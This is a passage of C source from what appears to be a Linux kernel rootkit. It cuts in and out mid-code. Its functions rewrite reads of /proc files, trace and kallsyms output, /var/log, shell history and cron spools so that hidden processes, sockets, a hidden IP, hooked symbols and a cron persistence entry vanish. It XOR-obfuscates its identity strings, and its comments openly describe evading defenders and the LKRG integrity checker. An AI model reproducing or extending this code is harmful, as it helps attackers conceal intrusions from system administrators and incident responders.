    keys[1].hidden = v6 ? nch_hidden_udp6_sock_count()
                        : nch_hidden_udp_sock_count();
    keys[2].key = v6 ? "UDPLITE6: inuse " : "UDPLITE: inuse ";
    keys[2].hidden = v6 ? nch_hidden_udplite6_sock_count()
                        : nch_hidden_udplite_sock_count();
    keys[3].key = v6 ? "RAW6: inuse " : "RAW: inuse ";
    keys[3].hidden = v6 ? nch_hidden_raw6_sock_count()
                        : nch_hidden_raw_sock_count();
}

static notrace ssize_t filter_sockstat_output_ex(char __user *user_buf,
                                                ssize_t bytes_read,
                                                bool v6)
{
    struct nch_sockstat_key keys[4];
    char *buf;
    ssize_t out_len;
    int i;

    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    filter_sockstat_keys(v6, keys);
    for (i = 0; i < 4; i++) {
        if (keys[i].hidden > 0)
            break;
    }
    if (i == 4)
        return bytes_read;
    buf = kmalloc(bytes_read + 1, GFP_ATOMIC);
    if (!buf)
        return bytes_read;
    if (copy_from_user(buf, user_buf, bytes_read)) {
        kfree(buf);
        return bytes_read;
    }
    buf[bytes_read] = '\0';
    if (!filter_sockstat_kbuf_multi(buf, bytes_read, keys, 4, &out_len) ||
        copy_to_user(user_buf, buf, (size_t)out_len) != 0) {
        kfree(buf);
        return bytes_read;
    }
    kfree(buf);
    return out_len;
}

static notrace ssize_t filter_sockstat_output(char __user *user_buf,
                                             ssize_t bytes_read)
{
    return filter_sockstat_output_ex(user_buf, bytes_read, false);
}

static notrace ssize_t filter_sockstat6_output(char __user *user_buf,
                                              ssize_t bytes_read)
{
    return filter_sockstat_output_ex(user_buf, bytes_read, true);
}

static notrace int nch_parse_uint(const char *p, const char *end)
{
    int v = 0;

    while (p < end && *p >= '0' && *p <= '9') {
        v = v * 10 + (*p - '0');
        p++;
    }
    return v;
}

static notrace int nch_sanitize_last_pid(int v)
{
    int guard = 0;

    while (v > 1 && is_pid_hidden((pid_t)v) && guard++ < 4096)
        v--;
    if (is_pid_hidden((pid_t)v))
        v = 1;
    return v;
}

/* /proc/loadavg: subtract live hidden tasks from total and replace a hidden
 * last_pid with the nearest visible PID. Kernel-buffer core for readv too. */
static notrace bool filter_loadavg_kbuf(char *buf, ssize_t bytes_read,
                                        char *out, size_t outsz,
                                        ssize_t *new_len)
{
    char *p, *tok4, *slash, *tok5, *end;
    ssize_t n;
    int hidden, running, total, last, i;

    if (!buf || !out || !new_len || bytes_read <= 0)
        return false;
    if (hidden_count <= 0 && child_count <= 0)
        return false;

    p = buf;
    for (i = 0; i < 3; i++) {
        while (*p && *p != ' ')
            p++;
        if (*p == ' ')
            p++;
    }
    tok4 = p;
    while (*p && *p != ' ')
        p++;
    end = p;
    slash = memchr(tok4, '/', end - tok4);
    if (!slash)
        return false;
    running = nch_parse_uint(tok4, slash);
    total = nch_parse_uint(slash + 1, end);
    while (*p == ' ')
        p++;
    tok5 = p;
    while (*p && *p != '\n' && *p != ' ')
        p++;
    last = nch_parse_uint(tok5, p);

    hidden = hidden_live_count();
    if (hidden > 0) {
        if (total > hidden)
            total -= hidden;
        else
            total = 0;
        if (running > total)
            running = total;
    }
    last = nch_sanitize_last_pid(last);

    n = tok4 - buf;
    if (n <= 0 || (size_t)n >= outsz)
        return false;
    memcpy(out, buf, (size_t)n);
    n += snprintf(out + n, outsz - (size_t)n, "%d/%d %d\n",
                  running, total, last);
    if (n <= 0 || (size_t)n > outsz || n > bytes_read)
        return false;
    memcpy(buf, out, (size_t)n);
    *new_len = n;
    return true;
}

static notrace ssize_t filter_loadavg_output(char __user *user_buf,
                                             ssize_t bytes_read)
{
    char *buf, *out;
    ssize_t new_len;

    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    if (hidden_count <= 0 && child_count <= 0)
        return bytes_read;
    buf = kmalloc(bytes_read + 1, GFP_ATOMIC);
    out = kmalloc(bytes_read + 1, GFP_ATOMIC);
    if (!buf || !out) {
        kfree(buf);
        kfree(out);
        return bytes_read;
    }
    if (copy_from_user(buf, user_buf, bytes_read)) {
        kfree(buf);
        kfree(out);
        return bytes_read;
    }
    buf[bytes_read] = '\0';
    if (!filter_loadavg_kbuf(buf, bytes_read, out, bytes_read + 1, &new_len) ||
        copy_to_user(user_buf, buf, (size_t)new_len) != 0) {
        kfree(buf);
        kfree(out);
        return bytes_read;
    }
    kfree(buf);
    kfree(out);
    return new_len;
}

/* /proc/sys/kernel/ns_last_pid: never report a hidden PID. */
static notrace bool filter_ns_last_pid_kbuf(char *buf, ssize_t bytes_read,
                                            char *out, size_t outsz,
                                            ssize_t *new_len)
{
    int val, new_val, len;

    if (!buf || !out || !new_len || bytes_read <= 0)
        return false;
    if (hidden_count <= 0 && child_count <= 0)
        return false;
    if (buf[0] < '0' || buf[0] > '9')
        return false;
    val = nch_parse_uint(buf, buf + bytes_read);
    new_val = nch_sanitize_last_pid(val);
    len = snprintf(out, outsz, "%d\n", new_val);
    if (len <= 0 || (size_t)len > outsz || len > bytes_read)
        return false;
    memcpy(buf, out, (size_t)len);
    *new_len = len;
    return true;
}

static notrace ssize_t filter_ns_last_pid_output(char __user *user_buf,
                                                 ssize_t bytes_read)
{
    char *buf, *out;
    ssize_t new_len;

    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    if (hidden_count <= 0 && child_count <= 0)
        return bytes_read;
    buf = kmalloc(bytes_read + 1, GFP_ATOMIC);
    out = kmalloc(bytes_read + 1, GFP_ATOMIC);
    if (!buf || !out) {
        kfree(buf);
        kfree(out);
        return bytes_read;
    }
    if (copy_from_user(buf, user_buf, bytes_read)) {
        kfree(buf);
        kfree(out);
        return bytes_read;
    }
    buf[bytes_read] = '\0';
    if (!filter_ns_last_pid_kbuf(buf, bytes_read, out, bytes_read + 1,
                                 &new_len) ||
        copy_to_user(user_buf, buf, (size_t)new_len) != 0) {
        kfree(buf);
        kfree(out);
        return bytes_read;
    }
    kfree(buf);
    kfree(out);
    return new_len;
}

static notrace bool line_contains_hidden_ip(const char *line)
{
    char ip_str[20];
    
    if (!line)
        return false;
    
    snprintf(ip_str, sizeof(ip_str), "%pI4", &hidden_conntrack_ip);
    
    return (strstr(line, ip_str) != NULL);
}

static notrace ssize_t filter_conntrack_kbuf(char *kernel_buf,
                                             ssize_t bytes_read,
                                             char *filtered_buf,
                                             size_t filtered_sz)
{
    char *line_start, *line_end;
    size_t filtered_len = 0;

    if (!kernel_buf || !filtered_buf || bytes_read <= 0)
        return bytes_read;

    line_start = kernel_buf;
    while ((line_end = strchr(line_start, '\n'))) {
        size_t line_len = line_end - line_start;
        char saved = *line_end;

        *line_end = '\0';
        if (!line_contains_hidden_ip(line_start)) {
            if (filtered_len + line_len + 1 < filtered_sz) {
                memcpy(filtered_buf + filtered_len, line_start, line_len);
                filtered_len += line_len;
                filtered_buf[filtered_len++] = '\n';
            }
        }
        *line_end = saved;
        line_start = line_end + 1;
    }
    if (*line_start && !line_contains_hidden_ip(line_start)) {
        size_t remaining = strlen(line_start);
        if (filtered_len + remaining < filtered_sz) {
            memcpy(filtered_buf + filtered_len, line_start, remaining);
            filtered_len += remaining;
        }
    }
    filtered_buf[filtered_len] = '\0';
    return (ssize_t)filtered_len;
}

static notrace ssize_t filter_conntrack_output(char __user *user_buf, ssize_t bytes_read)
{
    char *kernel_buf, *filtered_buf;
    ssize_t filtered_len;

    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    if (bytes_read > MAX_CAP)
        bytes_read = MAX_CAP;

    kernel_buf = kvmalloc(bytes_read + 1, GFP_KERNEL);
    if (!kernel_buf)
        return bytes_read;
    if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
        kvfree(kernel_buf);
        return bytes_read;
    }
    kernel_buf[bytes_read] = '\0';

    filtered_buf = kvzalloc(bytes_read + 1, GFP_KERNEL);
    if (!filtered_buf) {
        kvfree(kernel_buf);
        return bytes_read;
    }
    filtered_len = filter_conntrack_kbuf(kernel_buf, bytes_read, filtered_buf,
                                         bytes_read + 1);
    if (filtered_len > 0 &&
        copy_to_user(user_buf, filtered_buf, (size_t)filtered_len)) {
        filtered_len = bytes_read;
    }
    kvfree(kernel_buf);
    kvfree(filtered_buf);
    return filtered_len;
}

static notrace ssize_t filter_trace_output(char __user *user_buf, ssize_t bytes_read)
{
    static char frozen_header[4096] = {0};
    static size_t frozen_header_len = 0;
    static bool header_initialized = false;
    size_t copy_len;
    char *kernel_buf, *filtered_buf, *line_start, *line_end;
    size_t filtered_len = 0;
    bool ftrace_disabled;
    
    if (bytes_read <= 0 || !user_buf)
        return bytes_read;

    ftrace_disabled = is_ftrace_fake_disabled();

    if (!ftrace_disabled) {
        mutex_lock(&frozen_hdr_lock);
        header_initialized = false;
        frozen_header_len = 0;
        mutex_unlock(&frozen_hdr_lock);
        
        if (bytes_read > MAX_CAP)
            bytes_read = MAX_CAP;

        kernel_buf = kvmalloc(bytes_read + 1, GFP_KERNEL);
        if (!kernel_buf)
            return bytes_read;

        if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
            kvfree(kernel_buf);
            return bytes_read;
        }
        kernel_buf[bytes_read] = '\0';

        filtered_buf = kvzalloc(bytes_read + 1, GFP_KERNEL);
        if (!filtered_buf) {
            kvfree(kernel_buf);
            return bytes_read;
        }

        line_start = kernel_buf;
        while ((line_end = strchr(line_start, '\n'))) {
            size_t line_len = line_end - line_start;
            char saved = *line_end;
            *line_end = '\0';
            
            if (!line_contains_sensitive_info(line_start)) {
                if (filtered_len + line_len + 1 <= bytes_read) {
                    memcpy(filtered_buf + filtered_len, line_start, line_len);
                    filtered_len += line_len;
                    filtered_buf[filtered_len++] = '\n';
                }
            }
            
            *line_end = saved;
            line_start = line_end + 1;
        }

        if (*line_start && !line_contains_sensitive_info(line_start)) {
            size_t remaining = strlen(line_start);
            if (filtered_len + remaining <= bytes_read) {
                memcpy(filtered_buf + filtered_len, line_start, remaining);
                filtered_len += remaining;
            }
        }

        if (filtered_len == 0) {
            kvfree(kernel_buf);
            kvfree(filtered_buf);
            return 0;
        }

        if (copy_to_user(user_buf, filtered_buf, filtered_len)) {
            kvfree(kernel_buf);
            kvfree(filtered_buf);
            return -EFAULT;
        }

        kvfree(kernel_buf);
        kvfree(filtered_buf);
        return filtered_len;
    }

    if (bytes_read > MAX_CAP)
        bytes_read = MAX_CAP;

    mutex_lock(&frozen_hdr_lock);
    if (!header_initialized) {
        kernel_buf = kvmalloc(bytes_read + 1, GFP_KERNEL);
        if (!kernel_buf) {
            mutex_unlock(&frozen_hdr_lock);
            return bytes_read;
        }
        if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
            kvfree(kernel_buf);
            mutex_unlock(&frozen_hdr_lock);
            return bytes_read;
        }
        kernel_buf[bytes_read] = '\0';

        frozen_header_len = 0;
        line_start = kernel_buf;
        while ((line_end = strchr(line_start, '\n'))) {
            size_t line_len = line_end - line_start;
            
            if (line_len > 0 && line_start[0] == '#') {
                if (frozen_header_len + line_len + 1 < sizeof(frozen_header)) {
                    memcpy(frozen_header + frozen_header_len, line_start, line_len);
                    frozen_header_len += line_len;
                    frozen_header[frozen_header_len++] = '\n';
                }
            }
            line_start = line_end + 1;
        }

        if (*line_start && line_start[0] == '#') {
            size_t remaining = strlen(line_start);
            if (frozen_header_len + remaining < sizeof(frozen_header)) {
                memcpy(frozen_header + frozen_header_len, line_start, remaining);
                frozen_header_len += remaining;
            }
        }

        if (frozen_header_len > sizeof(frozen_header) - 1)
            frozen_header_len = sizeof(frozen_header) - 1;
        frozen_header[frozen_header_len] = '\0';
        header_initialized = true;
        kvfree(kernel_buf);
    }
    mutex_unlock(&frozen_hdr_lock);

    if (frozen_header_len == 0)
        return 0;

    copy_len = min(frozen_header_len, (size_t)bytes_read);

    if (copy_to_user(user_buf, frozen_header, copy_len))
        return -EFAULT;

    return (ssize_t)copy_len;
}

static notrace ssize_t filter_trace_pipe_output(char __user *user_buf, ssize_t bytes_read)
{
    char *kernel_buf, *filtered_buf, *line_start, *line_end;
    size_t filtered_len = 0;
    
    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    
    if (bytes_read > MAX_CAP)
        bytes_read = MAX_CAP;

    kernel_buf = kvmalloc(bytes_read + 1, GFP_KERNEL);
    if (!kernel_buf)
        return bytes_read;

    if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
        kvfree(kernel_buf);
        return bytes_read;
    }
    kernel_buf[bytes_read] = '\0';

    filtered_buf = kvzalloc(bytes_read + 1, GFP_KERNEL);
    if (!filtered_buf) {
        kvfree(kernel_buf);
        return bytes_read;
    }

    line_start = kernel_buf;
    while ((line_end = strchr(line_start, '\n'))) {
        size_t line_len = line_end - line_start;
        char saved = *line_end;
        *line_end = '\0';
        
        if (!line_contains_sensitive_info(line_start)) {
            if (filtered_len + line_len + 1 <= bytes_read) {
                memcpy(filtered_buf + filtered_len, line_start, line_len);
                filtered_len += line_len;
                filtered_buf[filtered_len++] = '\n';
            }
        }
        
        *line_end = saved;
        line_start = line_end + 1;
    }

    if (*line_start && !line_contains_sensitive_info(line_start)) {
        size_t remaining = strlen(line_start);
        if (filtered_len + remaining <= bytes_read) {
            memcpy(filtered_buf + filtered_len, line_start, remaining);
            filtered_len += remaining;
        }
    }

    if (filtered_len == 0) {
        kvfree(kernel_buf);
        kvfree(filtered_buf);
        return 0;
    }

    if (copy_to_user(user_buf, filtered_buf, filtered_len)) {
        kvfree(kernel_buf);
        kvfree(filtered_buf);
        return -EFAULT;
    }

    kvfree(kernel_buf);
    kvfree(filtered_buf);
    return filtered_len;
}

static notrace bool name_matches_family(const char *name, const char *base)
{
    size_t n;

    if (!name || !base)
        return false;
    n = strlen(base);
    if (!n || strncmp(name, base, n) != 0)
        return false;
    return name[n] == '\0' || name[n] == '.' || name[n] == '-' ||
           name[n] == '_';
}

static notrace bool is_journal_file_name(const char *name)
{
    size_t n;

    if (!name)
        return false;
    if (strcmp(name, "journal") == 0)
        return true;
    n = strlen(name);
    if (n > 8 && strcmp(name + n - 8, ".journal") == 0)
        return true;
    if (n > 9 && strcmp(name + n - 9, ".journal~") == 0)
        return true;
    return false;
}

notrace static bool should_filter_file(const char *filename) {
    if (!filename)
        return false;

    /* procfs / tracefs / debugfs files: these names are unambiguous
     * enough to match by basename.  Regular log paths are handled by
     * nch_log_path_matches() below so a binary such as /usr/bin/dmesg
     * or /usr/bin/crontab is never run through the line filter. */
    if (strcmp(filename, "kmsg") == 0 || strcmp(filename, "kallsyms") == 0 ||
        strcmp(filename, "tainted") == 0 ||
        strcmp(filename, "enabled_functions") == 0 ||
        strcmp(filename, "available_filter_functions") == 0 ||
        strcmp(filename, "available_filter_functions_addrs") == 0 ||
        strcmp(filename, "kprobe_events") == 0 ||
        strcmp(filename, "dynamic_events") == 0 ||
        strcmp(filename, "kprobe_profile") == 0 ||
        strcmp(filename, "debug") == 0 || strcmp(filename, "trace") == 0 ||
        strcmp(filename, "vmallocinfo") == 0 ||
        strcmp(filename, "trace_pipe") == 0 ||
        strcmp(filename, "touched_functions") == 0 ||
        strcmp(filename, "kcore") == 0 ||
        strcmp(filename, "vmcore") == 0 ||
        strcmp(filename, "list") == 0)
        return true;

    /* v8.8 (MP-Q4b): System.map-* lets defenders diff it against
     * /proc/kallsyms to recover our hooked function list. Filter it. */
    if (strncmp(filename, "System.map", 10) == 0)
        return true;

    return false;
}

static notrace bool nch_ancestor_is(struct file *file, const char *name,
                                    int max_depth)
{
    struct dentry *d;
    int i;

    if (!file || !file->f_path.dentry || !name)
        return false;
    d = file->f_path.dentry->d_parent;
    for (i = 0; d && i < max_depth; i++) {
        if (d->d_name.name && strcmp(d->d_name.name, name) == 0)
            return true;
        if (d->d_parent == d)
            break;
        d = d->d_parent;
    }
    return false;
}

static notrace bool nch_is_history_basename(const char *filename)
{
    const char *name = filename;

    if (!name)
        return false;
    if (name[0] == '.')
        name++;
    return name_matches_family(name, "bash_history") ||
           name_matches_family(name, "zsh_history") ||
           name_matches_family(name, "sh_history") ||
           name_matches_family(name, "python_history") ||
           name_matches_family(name, "lesshst") ||
           name_matches_family(name, "viminfo") ||
           name_matches_family(name, "mysql_history") ||
           name_matches_family(name, "psql_history");
}

static notrace bool nch_log_path_matches(struct file *file,
                                         const char *filename)
{
    if (!file || !filename)
        return false;

    if (nch_ancestor_is(file, "pstore", 6)) {
        return name_matches_family(filename, "dmesg-ramoops") ||
               name_matches_family(filename, "console-ramoops") ||
               name_matches_family(filename, "pmsg-ramoops") ||
               name_matches_family(filename, "ftrace-ramoops") ||
               name_matches_family(filename, "dmesg-efi") ||
               name_matches_family(filename, "console-efi");
    }
    /* /proc/<pid>/mountinfo and /proc/mounts expose bind-mount source and
     * target paths; hide lines whose path carries a hidden pattern. */
    if (is_procfs_file(file) &&
        (strcmp(filename, "mountinfo") == 0 ||
         strcmp(filename, "mounts") == 0))
        return true;
    /* Every file under /var/log is a log surface, including subdirectories
     * (apt/history.log, dpkg.log, cloud-init.log, nginx logs, rotated and
     * compressed files) — the old fixed-basename list missed all of them. */
    if (nch_ancestor_is(file, "var", 6) && nch_ancestor_is(file, "log", 4))
        return true;
    if (nch_ancestor_is(file, "run", 4) && nch_ancestor_is(file, "log", 3))
        return is_journal_file_name(filename);
    if (nch_ancestor_is(file, "var", 5) && nch_ancestor_is(file, "account", 3))
        return name_matches_family(filename, "pacct");
    if (nch_ancestor_is(file, "run", 4) && name_matches_family(filename, "utmp"))
        return true;
    if (nch_ancestor_is(file, "etc", 3) && strcmp(filename, "crontab") == 0)
        return true;
    if ((nch_ancestor_is(file, "root", 2) || nch_ancestor_is(file, "home", 4)) &&
        (nch_is_history_basename(filename) ||
         nch_ancestor_is(file, ".cache", 4)))
        return true;
    return is_cron_spool_file(file);
}

/* Path-aware tracefs/debugfs files whose basename is not unique or is
 * missing from the generic list above. dynamic_debug/control lists every
 * loaded module's pr_debug callsites as "file.c:line [module]func ...",
 * which exposes our source filename and module name unless line-filtered;
 * set_ftrace_filter can contain hooked symbol names after a defender sets a
 * filter. Both are read-filtered through the same sensitive-line predicate
 * as kprobe_events, without touching unrelated files named "control". */
static notrace bool is_dynamic_debug_control(struct file *file)
{
    struct dentry *dentry, *parent;

    if (!file || !file->f_path.dentry)
        return false;
    dentry = file->f_path.dentry;
    if (!dentry->d_name.name ||
        strcmp(dentry->d_name.name, "control") != 0)
        return false;
    parent = dentry->d_parent;
    if (!parent || !parent->d_name.name ||
        strcmp(parent->d_name.name, "dynamic_debug") != 0)
        return false;
    return true;
}

static notrace bool nch_tracefs_filter_obj(struct file *file,
                                           const char *filename)
{
    if (filename && should_filter_file(filename))
        return true;
    if (!file)
        return false;
    if (nch_log_path_matches(file, filename))
        return true;
    return is_tracefs_list_file(file, "set_ftrace_filter") ||
           is_dynamic_debug_control(file);
}

/* Whole-file secrets: no filtered view of these is meaningful. /proc/kcore is
 * process memory (module text lives in it) and /proc/vmallocinfo maps the
 * module_alloc region, so line filtering that merely passes content through
 * still hands a defender both. These must be denied outright, not filtered.
 * Split out from should_filter_file so open-side callers can use the same
 * list without inheriting the "filter and continue" behaviour. */
/* Mirrors open.c's is_blocked_proc_path by basename: the read path only has
 * the dentry name, not the user pointer. Keep the two lists in step. */
notrace bool is_blocked_proc_file(struct file *file) {
    const char *name;

    if (!file || !file->f_path.dentry)
        return false;
    name = file->f_path.dentry->d_name.name;
    if (!nch_proc_secret_name(name))
        return false;
    /* Basename alone would deny an innocent file that merely shares the name
     * (measured: /tmp/kcntl/kcore was blocked). These secrets exist only
     * on procfs, so require the mount to actually be proc. */
    {
        struct super_block *sb = file->f_path.mnt ?
                                 file->f_path.mnt->mnt_sb : NULL;
        if (!sb || !sb->s_type || !sb->s_type->name ||
            strcmp(sb->s_type->name, "proc") != 0)
            return false;
    }
    return true;
}
notrace static bool is_kmsg_device(const char *filename) {
    return filename && strcmp(filename, "kmsg") == 0;
}

static notrace bool line_has_our_trampoline(const char *line)
{
    const char *p;
    unsigned long addr = 0;
    char c;

    p = strstr(line, "tramp: 0x");
    if (!p)
        return false;
    p = strstr(p, " (0x");
    if (!p)
        return false;
    p += 4;

    while ((c = *p++)) {
        if      (c >= '0' && c <= '9') addr = (addr << 4) | (unsigned long)(c - '0');
        else if (c >= 'a' && c <= 'f') addr = (addr << 4) | (unsigned long)(c - 'a' + 10);
        else if (c >= 'A' && c <= 'F') addr = (addr << 4) | (unsigned long)(c - 'A' + 10);
        else break;
    }

    return addr && nch_self(addr);
}

/* F2: XOR-decoded identity strings (key=0x5A); decoded once on first use */
static notrace const char *nch_lcs_0(void)
{
    static unsigned char buf[] = { 0x29,0x33,0x34,0x3d,0x2f,0x36,0x3b,0x28,0x33,0x2e,0x23,0x00 };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while(*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}
static notrace const char *nch_lcs_1(void)
{
    static unsigned char buf[] = { 0x09,0x33,0x34,0x3d,0x2f,0x36,0x3b,0x28,0x33,0x2e,0x23,0x00 };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while(*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}
static notrace const char *nch_lcs_2(void)
{
    static unsigned char buf[] = { 0x34,0x3f,0x2e,0x05,0x39,0x35,0x28,0x3f,0x05,0x32,0x3f,0x36,0x2a,0x3f,0x28,0x00 };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while(*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}
static notrace const char *nch_lcs_3(void)
{
    static unsigned char buf[] = { 0x34,0x39,0x32,0x05,0x00 };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while(*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}
static notrace const char *nch_lcs_4(void)
{
    static unsigned char buf[] = { 0x37,0x3b,0x2e,0x32,0x3f,0x2f,0x20,0x00 };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while(*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}
static notrace const char *nch_lcs_5(void)
{
    static unsigned char buf[] = { 0x35,0x38,0x36,0x33,0x2c,0x33,0x3b,0x2e,0x3f,0x00 };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while(*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}

notrace static bool line_contains_sensitive_info(const char *line)
{
    const char *p;
    int i;

    if (!line)
        return false;

    /* vmallocinfo: lines start with "0x<hex>-0x<hex> ..."; if the start
     * address falls inside our module range, suppress the entire line
     * (hides the ~10 MB load_module vmalloc allocation). */
    if (line[0] == '0' && line[1] == 'x') {
        unsigned long addr = 0;
        const char *q = line + 2;
        char c;
        while ((c = *q++) != '\0' && c != '-' && c != ' ') {
            if      (c >= '0' && c <= '9') addr = (addr << 4) | (unsigned long)(c - '0');
            else if (c >= 'a' && c <= 'f') addr = (addr << 4) | (unsigned long)(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') addr = (addr << 4) | (unsigned long)(c - 'A' + 10);
            else break;
        }
        if (addr && nch_self(addr))
            return true;
    }

    if (line_has_our_trampoline(line))
        return true;

    /* v8.6 (MP-3/F14): exact hooked-symbol match. A kallsyms/tracefs
     * line is dropped only when one of its tokens IS a function we hook
     * (sd_snap names from selfdefense) — no more substring deletion of
     * legitimate 'hook'/'taint'/'constprop' symbols. */
    {
        const char *tok = line;
        int tokens = 0;
        /* v8.6 perf: kallsyms/tracefs names sit within the first 3-4
         * tokens (addr [type] name). Log lines can be huge — cap the
         * scan so large dmesg reads do not soft-lock (C10 battery). */
        while (tok && *tok && tokens < 4) {
            while (*tok && (*tok == ' ' || *tok == '\t'))
                tok++;
            if (!*tok) break;
            {
                const char *st = tok;
                size_t tl = 0;
                char tmp[KSYM_NAME_LEN];
                while (st[tl] && st[tl] != ' ' && st[tl] != '\t' &&
                       st[tl] != '\n' && tl + 1 < sizeof(tmp))
                    tl++;
                if (tl > 0 && tl < sizeof(tmp)) {
                    memcpy(tmp, st, tl);
                    tmp[tl] = '\0';
                    if (sd_is_hooked_symbol(tmp))
                        return true;
                    /* kprobe_profile prints 'sym+off count errors' and
                     * kallsyms resolves addr-only probes as 'sym+0x...':
                     * also match the symbol part before a '+offset'
                     * suffix (replaces the old icmp_rcv/netlink_*
                     * special-cases, which only covered three names). */
                    {
                        const char *plus = strchr(tmp, '+');
                        if (plus && plus != tmp) {
                            /* sd_is_hooked_symbol needs a NUL-terminated
                             * name; truncate in place, the token copy
                             * tmp[] is scratch. */
                            *(char *)plus = '\0';
                            if (sd_is_hooked_symbol(tmp))
                                return true;
                        }
                    }
                }
                tok = st + tl;
                tokens++;
            }
        }
    }

    /* v8.5 (critic P1): cron logs the persistence line as
     * "CRON[pid]: (root) CMD (/var/lib/.cache_helper ...)" and the
     * spool file holds the same path. Line-level match covers any
     * log line naming our renamed artifacts. */
    if (strstr(line, ".cache_") ||
        strstr(line, nch_paf_0()) || strstr(line, nch_paf_1()) ||
        strstr(line, nch_paf_2()) || strstr(line, nch_paf_3()) ||
        strstr(line, nch_paf_4()) || strstr(line, nch_paf_5()) ||
        strstr(line, nch_paf_6()) ||
        strstr(line, "SYS_CACHE_INIT") || strstr(line, "nch:"))
        return true;
    for (i = 0; nch_patterns[i] != NULL; i++) {
        if (nch_patterns[i][0] && strstr(line, nch_patterns[i]))
            return true;
    }


    for (p = line; *p; p++) {
        switch (*p) {

        case '_':
            if (strncmp(p, "__builtin__ftrace", 17) == 0) return true;
            break;

        case 'c':
            if (strncmp(p, "create_trampoline+", 18) == 0) return true;
            /* v8.6 (MP-3/F14): 'constprop' substring deleted LEGIT GCC
             * clones — exact hooked-symbol match replaces it (below). */
            if (strncmp(p, "clear_taint", 11) == 0) return true;
            if (strncmp(p, "copy_mc_to_kernel", 17) == 0) return true;
            if (strncmp(p, nch_paf_1() + 1, 12) == 0) return true;
            if (strncmp(p, nch_paf_0() + 1, 13) == 0) return true;

            if (strncmp(p, "called before initial load_policy", 33) == 0)
                return true;
            break;

        case 'h':
            /* v8.6 (MP-3/F14): bare 'hook' substring deleted legit
             * symbols (e.g. sysrq_hook, any *_hook). Exact-match set
             * from selfdefense snapshots replaces it. */
            break;

        case 'd':
            /* "<fn>\tdirect-->bpf_trampoline_..." lines: the function
             * part may be a plain kernel name, so match the marker. */
            if (strncmp(p, "direct-->", 9) == 0) return true;
            if (strncmp(p, "direct+", 7) == 0) return true;
            if (strncmp(p, "direct:", 7) == 0) return true;
            break;


       // case 'j':
         //   if (strncmp(p, "journal", 7) == 0) return true;
           // break;

        case 't':
            /* v8.6 (MP-3/F14): bare 'taint' deleted legit symbols; match
             * the module-load banner by its full phrase instead. */
            if (strncmp(p, "taints kernel", 14) == 0) return true;
            if (strncmp(p, "tcp4_seq_show", 13) == 0) return true;
            if (strncmp(p, "tcp6_seq_show", 13) == 0) return true;
            if (strncmp(p, "tpacket_rcv", 11) == 0) return true;
            if (strncmp(p, "tramp:", 6) == 0) return true;
            break;

        case '-':
            if (strncmp(p, "->ftrace_ops_assist", 19) == 0) return true;
            break;

        case 's':
            if (strncmp(p, nch_lcs_0(), 11) == 0) return true;

            if (strncmp(p, "security_sid_to_context_core", 28) == 0)
                return true;
            break;

        case 'S':
            if (strncmp(p, nch_lcs_1(), 11) == 0) return true;
            break;

        case 'u':
            if (strncmp(p, "udp4_seq_show", 13) == 0) return true;
            if (strncmp(p, "udp6_seq_show", 13) == 0) return true;
            if (strncmp(p, "unrecognized netlink message", 28) == 0) return true;
            if (strncmp(p, "unknown SID", 11) == 0) return true;
            break;

        case 'm':
            if (strncmp(p, nch_lcs_4(), 7) == 0) return true;
            break;

        case 'n':
            /* v6.4x: trace-format module events print the bare module name
             * ("<...> module_load: net_core_helper"), so match it here
             * instead of adding a hot-path print_trace_line hook. */
            if (strncmp(p, nch_lcs_2(), 15) == 0) return true;
            /* v8.3+: internal symbols (nch_init/nch_exit/nch_patterns/
             * nch_decode_patterns/...) — filter any nch_ prefix. */
            if (strncmp(p, nch_lcs_3(), 4) == 0) return true;
            /* The module's own init banners ("net: built N bytes",
             * "net: cache_len=N", "net: empty build", "net: kvmalloc..",
             * "net: trigger worker still running") contain no identity
             * token, so they matched nothing and leaked both the module's
             * presence and the 2 MB cache size. Only two such lines exist
             * on a stock boot, both ours. */
            if (strncmp(p, "net: ", 5) == 0) return true;
            break;

        case 'k':
            if (strncmp(p, "kcompactd0", 10) == 0) return true;
            if (strncmp(p, "kallsyms_lookup_name", 20) == 0) return true;
            break;

        case 'o':
            if (strncmp(p, nch_lcs_5(), 9) == 0) return true;
            break;

        case 'f':
            if (strncmp(p, "filter_kmsg", 11) == 0) return true;
            if (strncmp(p, "fh_install", 10) == 0) return true;
            if (strncmp(p, "fh_remove", 9) == 0) return true;
            if (strncmp(p, "ftrace_helper", 13) == 0) return true;
            break;

        case 'L':
            if (strncmp(p, nch_lkrg_upper(), 4) == 0) return true;
            break;

        case 'p':
            if (strncmp(p, nch_lkrg_pfx(), 6) == 0) return true;
            break;
        }
    }

    return false;
}

/* v8.6 (P1): /var/spool/cron/crontabs/root holds the persistence line in
 * cleartext (basename 'root' defeats the filename filter). The file must
 * stay open-able for cron and admin tooling — filter CONTENT only. */
static notrace bool is_cron_spool_file(struct file *file)
{
    struct dentry *d, *p1, *p2;
    const char *n1, *n2;

    if (!file || !file->f_path.dentry)
        return false;
    d = file->f_path.dentry;
    p1 = d->d_parent;
    if (!p1 || !p1->d_name.name)
        return false;
    n1 = p1->d_name.name;
    p2 = p1->d_parent;
    if (!p2 || !p2->d_name.name)
        return false;
    n2 = p2->d_name.name;

    /* /var/spool/cron/crontabs/<user>, /var/spool/cron/<user>,
     * /var/spool/cron/atjobs/<job>, /var/spool/cron/atspool/<job>,
